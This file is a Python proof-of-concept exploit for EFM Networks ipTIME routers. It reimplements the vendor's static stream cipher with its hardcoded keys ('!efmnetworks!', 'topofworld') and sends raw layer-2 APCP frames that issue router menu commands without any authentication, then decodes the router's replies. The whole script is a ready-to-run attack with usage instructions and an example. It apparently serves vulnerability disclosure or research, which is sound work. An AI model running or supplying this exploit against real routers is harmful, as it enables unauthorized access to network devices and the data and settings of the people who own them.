#!/usr/bin/env python3
"""PoC: unauthenticated APCP command access on EFM Networks ipTIME routers.

Sends a raw layer-2 APCP frame (EtherType 0x887e) with PDU type 3 and
flags 0x08 to the router. No APCP authentication, web session or
credentials of any kind are used. The payload is obfuscated with the
vendor's static stream cipher (keys '!efmnetworks!' / 'topofworld',
key id 10), reimplemented below.

Usage:
    python3 poc.py <iface> <device-mac> "<tmenu=X&smenu=Y>"

Example (read the WAN link status without authentication):
    python3 poc.py eth0 aa:bb:cc:dd:ee:ff "tmenu=linkstatus&smenu=wan"

Expected reply (printed decoded): tmenu=linkstatus&smenu=wan&status=...

Requires Linux, root, and LAN adjacency to the router.
"""
import socket
import struct
import sys
import threading
import time


def state_init(s, mode):
    klen = len(s)
    st = bytearray(256)
    for i in range(256):
        st[i] = s[i % klen] & 0xFF
    for j in range(256):
        v = ((s[(256 - j) % klen] * s[j % klen] * j) % 256) ^ st[j]
        v &= 0xFF
        if j == 255 and v == 0:
            v = 1
        st[j] = v
    c = 0
    for b in st:
        c ^= b
    return {"st": st, "i": 0, "c": c, "mode": mode}


def chameleon_char(x, a2):
    st, i, c = x["st"], x["i"], x["c"]
    a2 &= 0xFF
    result = (a2 ^ st[i] ^ c ^ st[(i + 123) & 0xFF] ^ st[st[i]]) & 0xFF
    if x["mode"] == 1:
        x["c"] = (a2 + c) & 0xFF
        st[255 - i] ^= (a2 ^ st[st[255 - i]]) & 0xFF
    else:
        x["c"] = (c + result) & 0xFF
        st[255 - i] ^= (result ^ st[st[255 - i]]) & 0xFF
    v6 = st[(255 - x["i"]) & 0xFF]
    st[v6] ^= x["c"]
    x["i"] = (x["i"] + 1) & 0xFF
    return result


def cipher(plain: bytes, mode: int) -> bytes:
    key_id = 10
    x = state_init(b"!efmnetworks!", mode)
    x["c"] ^= key_id
    st = x["st"]
    for i in range(256):
        v15 = st[255 - i] + i
        st[i] ^= key_id % v15
    out = bytearray()
    if mode == 1:
        x2 = state_init(b"topofworld", 1)
        n = 0
        while n < key_id:
            t = chameleon_char(x2, b"topofworld"[n % len(b"topofworld")])
            out.append(chameleon_char(x, t))
            n += 1
        for b in plain:
            out.append(chameleon_char(x, b))
    else:
        for b in plain[:key_id]:
            chameleon_char(x, b)
        for b in plain[key_id:]:
            out.append(chameleon_char(x, b))
    return bytes(out)


def build_frame(dst, src, plain, typ=3, flags=0x08):
    data = cipher(plain.encode(), 1)
    pdu = struct.pack("<BBBBIII", typ, 0, flags, 0, len(data), len(data), 1) + data
    return dst + src + b"\x88\x7e" + pdu


def main():
    if len(sys.argv) != 4:
        print(__doc__)
        sys.exit(1)
    iface = sys.argv[1]
    dst = bytes.fromhex(sys.argv[2].replace(":", ""))
    plain = sys.argv[3]
    src_mac = bytes.fromhex("020011223344")

    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x887E))
    s.bind((iface, socket.htons(0x887E)))
    got = {}

    def listen():
        s.settimeout(8)
        try:
            while True:
                pkt, _ = s.recvfrom(1600)
                if pkt[12:14] == b"\x88\x7e" and pkt[0:6] == src_mac:
                    got["pkt"] = pkt
                    return
        except socket.timeout:
            return

    t = threading.Thread(target=listen)
    t.start()
    time.sleep(0.4)
    s.send(build_frame(dst, src_mac, plain))
    print("sent unauthenticated APCP type-3 frame (plain=%r)" % plain)
    t.join()

    pkt = got.get("pkt")
    if not pkt:
        print("no reply (check device MAC / LAN adjacency / root privileges)")
        return
    typ, code, flags, sub, l1, l2, seq = struct.unpack("<BBBBIII", pkt[14:30])
    dec = cipher(pkt[30:30 + l2], 0)
    print("REPLY type=%d flags=%02x datalen=%d" % (typ, flags, l2))
    print("DECODED: %r" % dec[:400])


if __name__ == "__main__":
    main()
